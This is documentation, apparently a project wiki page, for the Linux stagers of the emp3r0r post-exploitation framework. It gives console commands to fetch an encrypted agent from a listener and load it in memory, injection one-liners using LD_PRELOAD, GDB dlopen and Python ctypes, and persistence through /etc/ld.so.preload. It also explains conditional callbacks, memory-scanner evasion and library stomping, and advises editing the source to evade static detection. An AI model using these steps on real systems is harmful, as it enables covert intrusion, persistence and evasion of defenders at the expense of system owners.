# Linux Stager

emp3r0r provides two types of stagers for Linux: the standard `stager` module and the advanced `shellcode_stager` module.

> [!IMPORTANT]
> **Recommended Method**: `shellcode_stager` is the **highly recommended** way to run emp3r0r on Linux targets. It offers superior stealth by loading the agent entirely in shared memory, avoiding disk artifacts.
> 
> **Operational Security (OpSec)**: Users are strongly advised to **modify the stager source code** (found in `core/modules/stager/` and `core/modules/shellcode_stager/`) before compilation. Customizing the code helps evade static detections and behavioral analysis.

## Standard Stager (`stager`)

The standard Linux stager is a small executable or shared library designed to download and execute the full emp3r0r agent payload. It supports AES encryption and compression to evade detection and ensure secure delivery.

### Features

- **Small Footprint**: Minimal code to download and execute the agent.
- **Encryption**: Uses AES-128-CTR to decrypt the payload.
- **Compression**: Supports DEFLATE compression to reduce payload size.
- **Flexible Delivery**: Downloads payload via HTTP.
- **Formats**: Can be built as an ELF executable or a Shared Object (`.so`).
- **Stealth**: The `.so` format is **highly recommended** for stealth. It can be loaded into existing processes or executed via `LD_PRELOAD`, making it significantly harder to detect compared to a standalone executable.

### Configuration

The stager is configured via the `stager` module in the emp3r0r console.

#### Options

| Option          | Description                                                             | Default |
| :-------------- | :---------------------------------------------------------------------- | :------ |
| `BUILD_EXE`     | Build as an executable (`yes`) or shared object (`no`).                 | `no`    |
| `ARCH`          | Target architecture (`amd64`, `386`, `arm`, `riscv64`).                   | `amd64` |
| `DOWNLOAD_HOST` | The emp3r0r listener that hosts the payload (or a reverse proxy to it). |         |
| `DOWNLOAD_PORT` | The port of the HTTP server.                                            | `8000`  |
| `DOWNLOAD_PATH` | The path to the payload on the server (e.g., `/agent`), HTTP only.      | `/`     |
| `DOWNLOAD_KEY`  | The AES key used to encrypt the payload.                                |         |
| `LISTENER_TYPE` | Listener protocol type: `HTTP`, `TCP`, or `UDP`.                        | `HTTP`  |

### Usage

1.  **Start the Listener**: Serve the encrypted agent payload with the emp3r0r listener (you can reverse proxy it, but the stager cannot pull from arbitrary servers).
2.  **Configure Stager**:
    ```bash
    use stager
    set DOWNLOAD_HOST 192.168.1.100
    set DOWNLOAD_PORT 8080
    set DOWNLOAD_PATH /agent.enc
    set DOWNLOAD_KEY my_secret_key
    set BUILD_EXE no
    run
    ```
    Pair this with an agent built using conditional C2 flags so it only calls home when your indicator is up:
    ```bash
    generate --type linux_executable --arch amd64 \
      --indicator https://example.com/ok.txt \
      --indicator-wait-min 60 --indicator-wait-max 180
    ```
    (`--indicator-wait-max` must be > 0 to enable conditional C2; see `generate -h`).
3.  **Deploy**: Upload `stager.so` (preferred) or `stager` to the target.
4.  **Execute**:
    - **Shared Object (`.so`)**:
      - **LD_PRELOAD** (easiest):
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB**: Inject into a running process (needs `ptrace`):
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **Language runtimes**:
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **Persistence**: Add to `/etc/ld.so.preload` (root) or patch a binary with `elf_patch`.
    - **Executable**: Run directly: `./stager`

With this flow, the stager decrypts in memory, launches the agent, and the agent waits on your indicator before calling C2, improving covertness.

## Shellcode Stager (`shellcode_stager`)

The `shellcode_stager` module is an advanced stager that loads the agent payload directly from memory, similar to sRDI (Shellcode Reflective DLL Injection) on Windows. This technique avoids writing the agent binary to disk, significantly improving stealth.

### Features

- **In-Memory Loading**: Loads ELF binaries directly from memory (sRDI-like).
- **Encryption & Compression**: Supports AES encryption and compression for the payload.
- **Multiple Protocols**: Supports HTTP, TCP, and UDP for payload delivery.
- **Shared Memory Execution**: Executes the agent in a shared memory space, allowing the stager to manage the agent's lifecycle (e.g., suspension and resumption).
- **Self-Suspension & Payload Rotation**: The agent can suspend itself and signal the stager to re-encrypt (rotate) the payload in memory with a new XOR key while idle, periodically rotating to evade memory scanners.
- **Library Stomping**: Can stomp (overwrite) existing system libraries in memory to host the agent/modules, restoring the original mappings when finished.

### Configuration

Use the `shellcode_stager` module in the emp3r0r console.

#### Options

| Option          | Description                                                             | Default |
| :-------------- | :---------------------------------------------------------------------- | :------ |
| `LISTENER_TYPE` | Listener protocol type: `HTTP`, `TCP`, or `UDP`.                        | `HTTP`  |
| `DOWNLOAD_HOST` | The host to download the payload from.                                  |         |
| `DOWNLOAD_PORT` | The port to download the payload from.                                  | `8000`  |
| `DOWNLOAD_PATH` | The path to download the payload from (HTTP only).                      | `/`     |
| `DOWNLOAD_KEY`  | The key to decrypt the payload.                                         |         |

### Usage

1.  **Start the Listener**: Ensure your listener is running and serving the payload.
2.  **Configure Stager**:
    ```bash
    use shellcode_stager
    set LISTENER_TYPE HTTP
    set DOWNLOAD_HOST 192.168.1.100
    set DOWNLOAD_PORT 8080
    set DOWNLOAD_PATH /agent.enc
    set DOWNLOAD_KEY my_secret_key
    run
    ```
3.  **Deploy**: The module will generate a shellcode payload that you can inject or execute on the target.

## Manual Compilation

You can also manually compile the stagers from source located in `core/modules/stager/` and `core/modules/shellcode_stager/`.

```bash
cd core/modules/stager
# Edit stager.c to set macros if needed, or pass them via make
make stager_so
```
